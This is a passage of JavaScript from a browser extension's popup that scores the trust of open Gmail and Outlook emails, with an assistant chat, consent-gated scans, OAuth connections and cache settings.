    chatAppend(localAnswer, "bot");
    return;
  }
  if (!athenaGeneralAiConfigured) {
    chatAppend("That question needs General AI. The managed service is not deployed yet; open Settings and save a Gemini API key once. Local A.E.G.I.S. explanations remain available without a key.", "bot");
    return;
  }
  athenaRequestInFlight = true;
  const pending = chatAppend("Athena is thinking…", "bot");
  const response = await sendRuntimeRequest("ATHENA_AI_ASK", {
    payload: {
      question: cleanQuestion,
      evidence: sanitizedEvidenceForAssistant()
    }
  });
  const responseText = response.ok ? response.result.answer : response.error;
  if (pending) pending.textContent = formatAthenaResponse(responseText || "No answer was returned.");
  athenaRequestInFlight = false;
}

chatForm?.addEventListener("submit", event => {
  event.preventDefault();
  const question = chatInput?.value.trim() || "";
  if (!question) return;
  chatInput.value = "";
  handleChatQuestion(question);
});

// ---------- Init ----------

async function init() {
  // BUG FIX (round-13): the About tab's version string was a hand-typed
  // literal in popup.html ("Version 0.12.0") that nobody remembered to bump
  // alongside manifest.json's real version — the two drifted apart (About
  // tab: 0.12.0 vs. the manifest / chrome://extensions "unpacked" version,
  // which was already several releases ahead). chrome.runtime.getManifest()
  // reads the actual installed manifest at runtime, so this can now never
  // go stale again — there is exactly one source of truth (manifest.json's
  // "version" field) and every surface that shows a version reads from it.
  const versionEl = document.getElementById("aboutVersion");
  if (versionEl) versionEl.textContent = chrome.runtime.getManifest().version;
  await Promise.all([renderGmailOAuthStatus(), renderOutlookOAuthStatus(), renderAthenaAiStatus()]);
  chatAppend("I am Athena, the A.E.G.I.S. AI assistant. I can explain the current scan locally and answer general questions when General AI is connected.", "bot");
  renderChatQuickReplies();

  // Issue #10: auto-scan (including URL scanning) now defaults ON, matching
  // content.js, so the open message scans itself without a click.
  const { autoScanEnabled = true, autoScanListEnabled = true } =
    await chrome.storage.local.get(["autoScanEnabled", "autoScanListEnabled"]);
  autoScanCheckbox.checked = autoScanEnabled;
  autoScanListCheckbox.checked = autoScanListEnabled;

  const [tab] = await chrome.tabs.query({ active: true, currentWindow: true });
  if (!tab) return renderEmpty("Open Gmail or Outlook Web to get started.");
  activeTabId = tab.id;
  activeTabUrl = tab.url || "";

  chrome.tabs.sendMessage(tab.id, { type: "GET_OPEN_EMAILS" }, async (response) => {
    if (chrome.runtime.lastError || !response || !response.emails || response.emails.length === 0) {
      renderEmpty("Open an email in Gmail or Outlook to see its trust score here.");
      return;
    }
    const currentMessage = response.messages?.[0] || { email: response.emails[0], subject: "" };
    currentEmail = currentMessage.email;
    currentSubject = currentMessage.subject || "";
    currentIdentity = currentMessage.messageIdentityKey ?? null;
    currentSnapshot = currentMessage.messageSnapshotKey ?? null;

    const { scanResultsByEmail = {}, lastScanError = null } = await chrome.storage.local.get(["scanResultsByEmail", "lastScanError"]);
    const existing = scanResultsByEmail[currentEmail.toLowerCase()];
    if (matchesOpenScan(existing)) {
      renderResult(existing);
    } else if (diagnosticMatchesCurrentMessage(lastScanError)) {
      renderScanFailure(lastScanError);
    } else if (autoScanEnabled) {
      renderEmpty("Scanning sender, message content, links and public domain records…");
      // The content script starts an automatic scan when the message opens.
      // Give that scan a short chance to publish its result before requesting
      // a fallback manual scan; otherwise opening the popup could launch a
      // second force-fresh DNS/RDAP/provider pipeline for the same message.
      setTimeout(async () => {
        if (!currentEmail || currentEmail !== currentMessage.email ||
            !sameMessageText(currentSubject, currentMessage.subject || "")) return;
        const { scanResultsByEmail: latestResults = {} } =
          await chrome.storage.local.get("scanResultsByEmail");
        const latest = latestResults[currentEmail.toLowerCase()];
        if (!matchesOpenScan(latest)) {
          requestManualScan("Completing sender and domain checks…");
        }
      }, 1200);
    } else {
      renderEmpty("Not yet scanned. Click the header inside the email, or use the Scan tab below, to check it.");
    }
    renderHistory(currentEmail);
  });

  renderZoneList();
  renderTrustedSenders();
  renderTrustedMessages();
  renderPrivacyActivity();
}

document.getElementById("openDashboardBtn")?.addEventListener("click", openAegisDashboard);
document.getElementById("openDashboardAboutBtn")?.addEventListener("click", openAegisDashboard);

// ---------- Scan + consent flow ----------

scanBtn.addEventListener("click", () => {
  if (!currentEmail) return;
  consentEmailEl.textContent = currentEmail;
  consentPanel.classList.remove("pd-hidden");
});

document.getElementById("consentDeny").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
});

document.getElementById("consentAllow").addEventListener("click", () => {
  consentPanel.classList.add("pd-hidden");
  requestManualScan("Scanning sender, message content, links and public domain records…");
});

// ---------- Settings ----------

autoScanCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanEnabled: autoScanCheckbox.checked });
});

autoScanListCheckbox.addEventListener("change", () => {
  chrome.storage.local.set({ autoScanListEnabled: autoScanListCheckbox.checked });
});

connectGmailBtn?.addEventListener("click", async () => {
  connectGmailBtn.disabled = true;
  gmailOAuthStatusEl.textContent = "Waiting for Google consent…";
  gmailOAuthMessage.textContent = "Choose the Gmail account shown in the open permission window.";
  const response = await sendRuntimeRequest("GMAIL_OAUTH_CONNECT");
  if (!response.ok) {
    paintGmailOAuthStatus({ configured: true, connected: false, enabled: false }, response.error || "Gmail connection was not completed.");
    return;
  }
  paintGmailOAuthStatus(response.status, "Connected with metadata-only access. Rescanning the open Gmail message now…");
  if (currentEmail && activeTabUrl.includes("mail.google.com")) {
    await requestManualScan("Reading Gmail's provider authentication results and rescanning…");
  }
});

disconnectGmailBtn?.addEventListener("click", async () => {
  disconnectGmailBtn.disabled = true;
  gmailOAuthStatusEl.textContent = "Disconnecting…";
  const response = await sendRuntimeRequest("GMAIL_OAUTH_DISCONNECT");
  if (!response.ok) {
    disconnectGmailBtn.disabled = false;
    gmailOAuthMessage.textContent = response.error || "Could not disconnect Gmail.";
    return;
  }
  await chrome.storage.local.remove(["scanResultsByEmail", "lastScan"]);
  paintGmailOAuthStatus(response.status, "Gmail permission was revoked. Standard local scanning is still active.");
  disconnectGmailBtn.disabled = false;
  if (currentEmail && activeTabUrl.includes("mail.google.com")) {
    await requestManualScan("Gmail disconnected. Rescanning in standard local mode…");
  }
});

connectOutlookBtn?.addEventListener("click", async () => {
  connectOutlookBtn.disabled = true;
  outlookOAuthStatusEl.textContent = "Waiting for Microsoft consent…";
  outlookOAuthMessage.textContent = "Choose your Microsoft account and approve Mail.ReadBasic in the permission window.";
  const response = await sendRuntimeRequest("OUTLOOK_OAUTH_CONNECT");
  if (!response.ok) {
    paintOutlookOAuthStatus({ configured: true, connected: false, enabled: false }, response.error || "Outlook connection was not completed.");
    return;
  }
  paintOutlookOAuthStatus(response.status, "Connected for this browser session. Rescanning the open Outlook message now…");
  if (currentEmail && activeTabUrl.includes("outlook.")) {
    await requestManualScan("Reading Microsoft provider headers and rescanning…");
  }
});

disconnectOutlookBtn?.addEventListener("click", async () => {
  disconnectOutlookBtn.disabled = true;
  outlookOAuthStatusEl.textContent = "Disconnecting…";
  const response = await sendRuntimeRequest("OUTLOOK_OAUTH_DISCONNECT");
  if (!response.ok) {
    disconnectOutlookBtn.disabled = false;
    outlookOAuthMessage.textContent = response.error || "Could not disconnect Outlook.";
    return;
  }
  await chrome.storage.local.remove(["scanResultsByEmail", "lastScan"]);
  paintOutlookOAuthStatus(response.status, "The local Outlook session token was cleared. Standard local scanning is still active.");
  disconnectOutlookBtn.disabled = false;
  if (currentEmail && activeTabUrl.includes("outlook.")) {
    await requestManualScan("Outlook disconnected. Rescanning in standard local mode…");
  }
});

const dashboardSharing = document.getElementById("dashboardSharingEnabled");
const sharingStatus = document.getElementById("dashboardSharingStatus");
function showSharingState(enabled) {
  dashboardSharing.checked = enabled === true;
  dashboardSharing.disabled = false;
  sharingStatus.textContent = dashboardSharing.checked
    ? "Sharing is on. Turn it off to stop future transfers. Clear or close the dashboard to discard received summaries."
    : "Sharing is off. The dashboard can still check the extension connection.";
}
chrome.storage.local.get("dashboardSharingEnabled").then(
  data => showSharingState(data.dashboardSharingEnabled),
  () => { sharingStatus.textContent = "Sharing setting unavailable. Reopen Settings to check."; }
);
dashboardSharing.addEventListener("change", async () => {
  dashboardSharing.disabled = true;
  const enabled = dashboardSharing.checked;
  try {
    await chrome.storage.local.set({ dashboardSharingEnabled: enabled });
    showSharingState(enabled);
  } catch {
    showSharingState(!enabled);
    sharingStatus.textContent = "Change not saved. Check the setting again before opening the dashboard.";
  }
});

const clearCacheBtn = document.getElementById("clearCacheBtn");
if (clearCacheBtn) {
  clearCacheBtn.addEventListener("click", async () => {
    // Clears only the per-sender score cache (scanResultsByEmail/lastScan) —
    // deliberately NOT contactWhitelist, so trusted contacts stay trusted.
    // Useful after a fix that changes how a sender is identified: an old,
    // wrongly-keyed cache entry from before the fix can otherwise keep
    // showing a stale score for that sender indefinitely, since this cache
    // has no TTL (it's pruned by count, not by age).
    await chrome.storage.local.remove(["scanResultsByEmail", "lastScan"]);
    clearCacheBtn.textContent = "Cleared";
    clearCacheBtn.disabled = true;
    setTimeout(() => {
      clearCacheBtn.textContent = "Clear scan cache";
      clearCacheBtn.disabled = false;
    }, 1500);
    if (currentEmail) await loadAndRenderCurrentEmail();
  });
}

if (clearPrivacyLogBtn) {
  clearPrivacyLogBtn.addEventListener("click", async () => {
    await chrome.storage.local.set({ privacyActivityLog: [] });
    clearPrivacyLogBtn.textContent = "Activity log cleared";
    setTimeout(() => { clearPrivacyLogBtn.textContent = "Clear activity log"; }, 1500);
  });
}

init();
